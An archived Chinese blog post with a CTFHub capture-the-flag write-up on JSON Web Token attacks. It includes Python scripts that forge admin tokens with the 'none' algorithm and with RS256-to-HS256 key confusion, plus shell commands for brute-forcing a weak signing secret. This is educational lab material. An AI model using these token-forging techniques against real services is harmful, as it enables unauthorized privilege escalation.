---
title: ctfhub-jwt | s1rius' space
author: s1rius
blog_name: s1rius' space
blog_url: https://blog.s1rius.space/
source_url: https://blog.s1rius.space/2022/09/jwt
published_at: '2025-11-03'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- s1rius
- sec
- ctf
- web
- technology
summary: ctfhub jwt
license: 版权归原作者所有
content_hash: sha256:c9020fd0bb363b13416798c5ea946b1d5ffee596e7b600f102722971b464bc15
---

> **原文标题**：ctfhub-jwt | s1rius' space
> **作者 / 博客**：s1rius（[s1rius' space](https://blog.s1rius.space/)）
> **原文链接**：<https://blog.s1rius.space/2022/09/jwt>
> **发布日期**：2025-11-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

S1riusのAI摘要

MiMo-2.6-Flash

这里是S1rius AI，这篇文章主要介绍了CTFhub-JWT比赛中涉及的一些关键技术和解决方案。文章首先概述了JWT的基础知识，包括其组成部分和如何解码。接着，文章详细描述了如何处理敏感信息泄露的问题，通过 jwt.io 解码来查看消息头，并提到了文件名导致的脚本运行错误。文章还讨论了无签名的JWT问题，以及如何使用jwt-cracker工具来破解弱密钥。此外，文章还探讨了如何修改签名算法，从RS256改为HS256，并使用公钥进行加密构造token。最后，文章通过借用他人的脚本成功解决了问题，并验证了token的有效性。

ctfhub-jwt

## 基础知识

题目附件：[jwt 基础知识](https://www.wolai.com/ctfhub/hcFRbVUSwDUD1UTrPJbkob)

flag 在下面

需要了解一下 jwt 组成部分

## 敏感信息泄露

随便输个

进去查消息头

然后在

[jwt.io](https://jwt.io/)

decode 一共两部分 ag 是另一半

![请添加图片描述](./images/01.webp)

## 无签名

Python

```python
import jwt
algorithm="none"
payload = {
  "username": "admin",
  "password": "admin",
  "role":"admin"
  }
key = ""
encoded = jwt.encode(payload,key,algorithm)
print(encoded)
```

jwt 的签名可以为无

> 今天写这个脚本的时候命名为 jwt.py
>
> 结果报错 但是系统环境运行正常
>
> 才知道是文件名的事
>
> import jwt 他先自己引用自己了

抓包

把 cookie 里的 token 改为这脚本的运行结果

## 弱密钥

需要用到[jwt-cracker](https://github.com/brendan-rius/c-jwt-cracker)

依次执行即可

Shell

```shell
git clone https://github.com/brendan-rius/c-jwt-cracker
./c-jwt-cracker
make
./jwtcrack eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6IjEiLCJwYXNzd29yZCI6IjEiLCJyb2xlIjoiZ3Vlc3QifQ.w4i8KWRWmY_xTYtRnFZnp5vLIxPG2abCly6lW6QxTKs
```

然后得出该 jwt 密钥

然后放之前那个网站

改 role 为 admin

![请添加图片描述](./images/02.webp)

![请添加图片描述](./images/03.webp)

返回提交 token

![请添加图片描述](./images/04.webp)

## 修改签名算法

把 cookie 清空后提交用户名密码

得到一串 jwt

丢进

![请添加图片描述](./images/05.webp)

发现是 RS256 编码（不对称式编码)

需要改为对称式编码

如 HS256

题目中给了 public key

用 PUBLIC_KEY 采用 HS256 进行加密 payload 构造 token

借用[大神 h0ld1rs](https://blog.csdn.net/loseheart157)的脚本

> 无签名那段脚本
>
> 是勉勉强强写出来的
>
> 这题就先用大神的脚本吧
>
> 我太菜了

Python

```python
## coding=GBK
import hmac
import hashlib
import base64

file = open('publickey.pem')#需要将文中的publickey下载	与脚本同目录
key = file.read()

## Paste your header and payload here
header = '{"typ": "JWT", "alg": "HS256"}'
payload = '{"username": "admin", "role": "admin"}'

## Creating encoded header
encodeHBytes = base64.urlsafe_b64encode(header.encode("utf-8"))
encodeHeader = str(encodeHBytes, "utf-8").rstrip("=")

## Creating encoded payload
encodePBytes = base64.urlsafe_b64encode(payload.encode("utf-8"))
encodePayload = str(encodePBytes, "utf-8").rstrip("=")

## Concatenating header and payload
token = (encodeHeader + "." + encodePayload)

## Creating signature
sig = base64.urlsafe_b64encode(hmac.new(bytes(key, "UTF-8"), token.encode("utf-8"), hashlib.sha256).digest()).decode("UTF-8").rstrip("=")

print(token + "." + sig)
```

运行后把 token 返回去验证

成功

![请添加图片描述](./images/06.webp)

![请添加图片描述](./images/07.webp)

[#web](/tags/web/) [#jwt](/tags/jwt/) [#json web token](/tags/json%20web%20token/)

**文章作者：** [s1rius](https://blog.s1rius.space)

**本文链接：** <https://blog.s1rius.space/2022/09/jwt/>

**版权声明：**
本博客所有文章除特别声明外，均采用
 [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)
许可协议，转载请注明出处！

打赏支持      复制文章链接
